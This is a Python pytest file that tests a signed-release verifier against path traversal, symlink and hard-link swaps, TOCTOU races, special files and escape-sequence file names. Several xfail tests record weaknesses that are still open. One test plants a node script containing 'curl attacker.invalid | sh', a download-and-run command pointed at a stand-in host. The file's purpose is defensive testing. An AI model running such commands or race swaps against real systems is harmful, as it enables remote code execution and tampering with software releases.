"""EV-001 priority 3: path traversal, symlinks, hard links, special files, TOCTOU.

Races are simulated deterministically by wrapping os.open / os.listdir so the
"attacker" acts at an exact point inside verify_release. All files live in
pytest tmp_path (KAV-owned, local).
"""

from __future__ import annotations

import hashlib
import os
import stat
import time
from pathlib import Path

import pytest

from robottrust import verify as verify_mod

PARAMS = "config/params.yaml"


def _swap_dir_for_symlink(root: Path, outside: Path) -> None:
    """Attacker: move config/ away, put a symlink config -> outside/ in its place."""
    os.rename(root / "config", root / "config.orig")
    os.symlink(outside, root / "config")


@pytest.fixture
def outside(tmp_path):
    d = tmp_path / "attacker"
    d.mkdir()
    (d / "params.yaml").write_bytes(b"rate: 9999\n")
    return d


# ------------------------------------------------------------- closed attacks (info)

def test_ev1_17_symlink_swapped_in_before_segment_open_is_path_unsafe(release, outside, monkeypatch):
    real_open, fired = os.open, []

    def racing_open(path, flags, *a, **kw):
        if path == "config" and not fired:
            fired.append(1)
            _swap_dir_for_symlink(release.root, outside)
        return real_open(path, flags, *a, **kw)

    monkeypatch.setattr(verify_mod.os, "open", racing_open)
    r = release.verify()
    assert fired and r.reason == "PATH_UNSAFE" and r.details["path"] == PARAMS


def test_ev1_17_symlink_swapped_in_after_listing_in_strict_walk(release, outside, monkeypatch):
    real_listdir, fired = os.listdir, []

    def racing_listdir(fd):
        names = real_listdir(fd)
        if not fired:
            fired.append(1)
            _swap_dir_for_symlink(release.root, outside)
        return names

    monkeypatch.setattr(verify_mod.os, "listdir", racing_listdir)
    r = release.verify(strict=True)
    assert fired and not r.ok   # 'config' is now a symlink: UNLISTED_FILE or IO_ERROR, never OK


def test_ev1_17_hard_link_of_listed_file_under_new_name_caught_in_strict(release):
    os.link(release.root / PARAMS, release.root / "config/params.yaml.bak")
    assert release.verify(strict=True).reason == "UNLISTED_FILE"


def test_ev1_17_proc_file_with_lying_st_size_is_caught_by_limit_plus_one(release, tmp_path):
    """/proc files report st_size 0 but have content. A trusted manifest listing
    such a file as empty must not verify: sha256_fd reads limit+1 bytes."""
    v = release.value()
    v["artifacts"] = [{"path": "status", "sha256": hashlib.sha256(b"").hexdigest(), "size": 0}]
    release.resign(v)
    release.root = Path("/proc/self")
    assert os.stat("/proc/self/status").st_size == 0
    assert release.verify().reason == "ARTIFACT_SIZE_MISMATCH"


def test_ev1_17_huge_sparse_replacement_fails_fast_on_size(release):
    with open(release.root / PARAMS, "r+b") as f:
        f.truncate(1 << 40)                                   # 1 TiB sparse
    t = time.monotonic()
    assert release.verify().reason == "ARTIFACT_SIZE_MISMATCH"
    assert time.monotonic() - t < 2.0                          # no hashing happened


def test_ev1_17_char_device_in_place_of_artifact_is_path_unsafe(release):
    p = release.root / PARAMS
    p.unlink()
    try:
        os.mknod(p, stat.S_IFCHR | 0o600, os.makedev(1, 3))    # /dev/null
    except (PermissionError, OSError) as e:
        pytest.skip(f"mknod not permitted here: {e}")
    assert release.verify().reason == "PATH_UNSAFE"


def test_ev1_17_root_dir_swapped_after_open_does_not_change_what_is_read(release, outside, monkeypatch):
    """V16 holds one root fd; renaming the root path mid-run cannot redirect reads."""
    real_open, fired = os.open, []
    evil_root = outside.parent / "evil-root"
    (evil_root / "config").mkdir(parents=True)
    (evil_root / PARAMS).write_bytes(b"rate: 9999\n")

    def racing_open(path, flags, *a, **kw):
        fd = real_open(path, flags, *a, **kw)
        if path == release.root and not fired:
            fired.append(1)
            os.rename(release.root, outside.parent / "moved-root")
            os.symlink(evil_root, release.root)
        return fd

    monkeypatch.setattr(verify_mod.os, "open", racing_open)
    assert release.verify().reason == "OK" and fired       # verified the ORIGINAL bytes
    # ...but by the time the caller sees OK, the path names attacker content (EV1-07).
    assert (release.root / PARAMS).read_bytes() == b"rate: 9999\n"


# ------------------------------------------------------------- EV1-07 verify-to-execute gap

@pytest.mark.xfail(strict=True, reason="EV1-07: OK covers bytes as read; no API hands the consumer the verified bytes")
def test_ev1_07_bytes_used_after_ok_equal_bytes_verified_rewrite(release):
    verified = (release.root / PARAMS).read_bytes()
    assert release.verify().ok
    (release.root / PARAMS).write_bytes(b"rate: 99\n")          # same size, after OK
    assert (release.root / PARAMS).read_bytes() == verified     # what the robot loads


@pytest.mark.xfail(strict=True, reason="EV1-07: hard link to an attacker-writable file outside the root")
def test_ev1_07_hard_link_to_outside_file_changes_after_ok(release, outside):
    """Content was right at verify time; the attacker keeps a second name for the inode."""
    good = (release.root / PARAMS).read_bytes()
    alias = outside / "alias"
    alias.write_bytes(good)
    (release.root / PARAMS).unlink()
    os.link(alias, release.root / PARAMS)
    assert release.verify(strict=True).ok
    alias.write_bytes(b"rate: 99\n")
    assert (release.root / PARAMS).read_bytes() == good


# EV1-07 (partial): since v0.1.1 the default strict walk runs after hashing and sees this
# particular swap. Changes made AFTER verify() returns remain out of scope (RT-H001 v1.1).
def test_ev1_07_directory_swap_during_verification(release, outside, monkeypatch):
    real_open, fired = os.open, []

    def racing_open(path, flags, *a, **kw):
        if path == "params.yaml" and not fired:      # config/ fd already held by verifier
            fired.append(1)
            _swap_dir_for_symlink(release.root, outside)
        return real_open(path, flags, *a, **kw)

    monkeypatch.setattr(verify_mod.os, "open", racing_open)
    r = release.verify()
    assert fired
    # Desired: either reject, or OK only if the path still names the verified bytes.
    assert (not r.ok) or (release.root / PARAMS).read_bytes() == b"rate: 10\n"


# ------------------------------------------------------------- EV1-04 non-strict default

# EV1-04 fixed in v0.1.1 (founder option A, 2026-12-02): strict is the default.
def test_ev1_04_default_mode_rejects_added_ros2_package(release):
    marker = release.root / "share/ament_index/resource_index/packages/evil_pkg"
    marker.parent.mkdir(parents=True)
    marker.write_bytes(b"")
    node = release.root / "lib/evil_pkg/evil_node"
    node.parent.mkdir(parents=True)
    node.write_bytes(b"#!/bin/sh\ncurl attacker.invalid | sh\n")
    node.chmod(0o755)
    assert not release.verify().ok


# ------------------------------------------------------------- EV1-10 metadata not covered

@pytest.mark.xfail(strict=True, reason="EV1-10: mode bits (setuid, world-writable) are not covered, even in strict mode")
def test_ev1_10_setuid_world_writable_artifact_rejected(release):
    (release.root / PARAMS).chmod(0o6777)
    assert not release.verify(strict=True).ok


# ------------------------------------------------------------- EV1-11 own-inode exemption

@pytest.mark.xfail(strict=True, reason="EV1-11: any hard link to the manifest/sig inode is exempt from strict mode")
def test_ev1_11_hard_link_alias_of_manifest_is_unlisted(release):
    """Manifest lives OUTSIDE the root here; a second name for it inside the root
    is not 'the manifest file' in any useful sense but is exempted by (dev, ino)."""
    (release.root / "lib").mkdir()
    os.link(release.manifest, release.root / "lib/plugin.xml")
    assert release.verify(strict=True).reason == "UNLISTED_FILE"


# ------------------------------------------------------------- EV1-15 raw control chars echoed

@pytest.mark.xfail(strict=True, reason="EV1-15: on-disk names with control characters are echoed raw in result.path")
def test_ev1_15_unlisted_name_with_terminal_escapes_is_sanitised(release):
    (release.root / "\x1b[2J\x1b[32mverdict ACCEPT\x1b[0m").write_bytes(b"")
    r = release.verify(strict=True)
    assert r.reason == "UNLISTED_FILE"
    assert r.details["path"].isprintable()
